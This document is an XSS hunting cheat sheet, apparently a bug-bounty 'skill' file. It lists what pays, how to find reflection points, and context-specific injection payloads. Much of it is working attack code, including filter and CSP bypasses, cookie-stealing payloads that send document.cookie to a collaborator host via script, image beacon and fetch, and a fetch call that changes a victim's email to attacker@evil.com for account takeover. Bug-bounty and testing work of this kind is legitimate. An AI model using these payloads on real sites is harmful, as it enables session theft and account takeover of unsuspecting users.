# Skill: XSS (Cross-Site Scripting)

## What Pays vs What Doesn't

### PAYS (report these)
- **Stored XSS** on any page (especially admin panels, user profiles, comments)
- **Reflected XSS** on pages with sensitive data (can steal sessions)
- **XSS → Account Takeover chain** (steal cookie, bypass CSP via JSONP, etc.)
- **XSS on admin panel** = Critical (affects ALL users via admin)
- **DOM XSS on pages with postMessage** accepting untrusted origins
- **XSS via file upload** (SVG, HTML file, PDF.js)

### DOESN'T PAY (skip these)
- Self-XSS (you can only attack yourself)
- XSS behind login with no escalation path
- XSS in `HttpOnly` cookie context (can't steal the cookie)
- XSS with strong CSP blocking execution and no bypass
- XSS in sandboxed iframe

## Hunting Methodology

### Step 1: Find Reflection Points
Test EVERY input that reflects in HTML output:
```
- URL parameters
- Form fields
- Search boxes
- Headers (User-Agent, Referer, X-Forwarded-For)
- Cookies (decoded and reflected)
- File upload filenames
- JSON/XML fields that render in browser
- Error messages
- Path parameters (/search/PAYLOAD)
```

### Step 2: Identify Context
Determine WHERE your input lands in the HTML:
```html
<!-- Context 1: HTML body -->
<div>YOUR_INPUT</div>
Payload: <script>alert(1)</script>
Payload: <img src=x onerror=alert(1)>

<!-- Context 2: HTML attribute (unquoted) -->
<input value=YOUR_INPUT>
Payload: onmouseover=alert(1)

<!-- Context 3: HTML attribute (single-quoted) -->
<input value='YOUR_INPUT'>
Payload: ' onmouseover='alert(1)

<!-- Context 4: HTML attribute (double-quoted) -->
<input value="YOUR_INPUT">
Payload: " onmouseover="alert(1)

<!-- Context 5: JavaScript string -->
<script>var x = "YOUR_INPUT";</script>
Payload: ";alert(1)//
Payload: \";alert(1)//

<!-- Context 6: JavaScript string (single-quoted) -->
<script>var x = 'YOUR_INPUT';</script>
Payload: ';alert(1)//

<!-- Context 7: URL/href attribute -->
<a href="YOUR_INPUT">
Payload: javascript:alert(1)

<!-- Context 8: Template literal -->
`Hello ${YOUR_INPUT}`
Payload: ${alert(1)}
```

### Step 3: Probe for Filtering
```
Canary first: test123xsstest123
Then try: <script>
Then: <img src=x>
Then: onerror=
Then: javascript:
Observe what gets stripped/encoded to understand the filter
```

## Bypass Techniques

### Tag/Script Bypass
```html
<!-- If <script> is filtered -->
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
<select autofocus onfocus=alert(1)>
<textarea autofocus onfocus=alert(1)>
<keygen autofocus onfocus=alert(1)>
<video src=1 onerror=alert(1)>
<audio src=1 onerror=alert(1)>
<details open ontoggle=alert(1)>
<iframe onload=alert(1) src=javascript:1>

<!-- Case variation -->
<ScRiPt>alert(1)</sCrIpT>
<IMG SRC=x OnErRoR=alert(1)>

<!-- HTML entities -->
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>
```

### Filter Bypass
```html
<!-- Space alternatives -->
<img/src=x/onerror=alert(1)>
<svg%09onload=alert(1)>
<img src="x" onerror	=alert(1)>

<!-- Quote bypass -->
<img src=x onerror=alert`1`>
<img src=x onerror=alert(String.fromCharCode(49))>

<!-- Encoding tricks -->
<a href="javascript&#58;alert(1)">
<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">
```

### CSP Bypass
```javascript
// Find JSONP endpoints
https://target.com/api/callback=alert(1)
https://accounts.google.com/o/oauth2/revoke?callback=alert(1)

// Angular (ng-app) CSP bypass
{{constructor.constructor('alert(1)')()}}

// Script gadgets in whitelisted domains
// Check: https://github.com/mozilla/eslint-plugin-no-unsanitized

// nonce leakage via Referer header
// base tag injection
<base href="https://evil.com/">
```

## Cookie Stealing Payload (Session Hijack)
```javascript
// Basic cookie theft
<script>document.location='https://YOURCOLLABORATOR.oast.fun/?c='+document.cookie</script>

// Image beacon (less obvious)
<img src=x onerror="this.src='https://YOURCOLLABORATOR.oast.fun/?c='+document.cookie">

// fetch (bypasses some CSP)
<script>fetch('https://YOURCOLLABORATOR.oast.fun/?c='+btoa(document.cookie))</script>

// XSS Hunter payload
<script src=https://js.rip/YOURUSERNAME></script>
```

## DOM XSS Sources & Sinks

### Sources (attacker-controlled input)
```javascript
document.URL, document.location, document.referrer
location.search, location.hash, location.href
window.name, document.cookie
postMessage data
localStorage, sessionStorage
```

### Sinks (dangerous functions)
```javascript
document.write()
document.writeln()
innerHTML, outerHTML
insertAdjacentHTML()
eval()
setTimeout(STRING), setInterval(STRING)
Function(STRING)
$.html(), $(STRING)
location = STRING
location.href = STRING
```

### Finding DOM XSS
```bash
# Automated
dalfox url https://target.com --deep-domxss
nuclei -t dast/vulnerabilities/xss/ -u https://target.com

# Manual: search JS files for sinks
grep -r "innerHTML\|document.write\|eval(" js_files/
grep -r "location.hash\|location.search" js_files/
```

## Tools
```bash
# XSS scanning
dalfox url "https://target.com/search?q=FUZZ" -b https://COLLABORATOR
kxss < urls.txt              # Quick reflected XSS check
# Burp Scanner active scan on all forms
# XSS Hunter: xsshunter.com (blind XSS)
```

## Escalation: XSS → Full Account Takeover
```javascript
// 1. Steal cookie → replay in browser → ATO
// 2. Change email via CSRF (combine XSS + CSRF)
fetch('/api/account/email', {
  method: 'POST',
  body: JSON.stringify({email: 'attacker@evil.com'}),
  credentials: 'include',
  headers: {'Content-Type': 'application/json'}
});
// 3. Add attacker's SSH key / OAuth app
// 4. Exfiltrate CSRF token → chain with CSRF
```
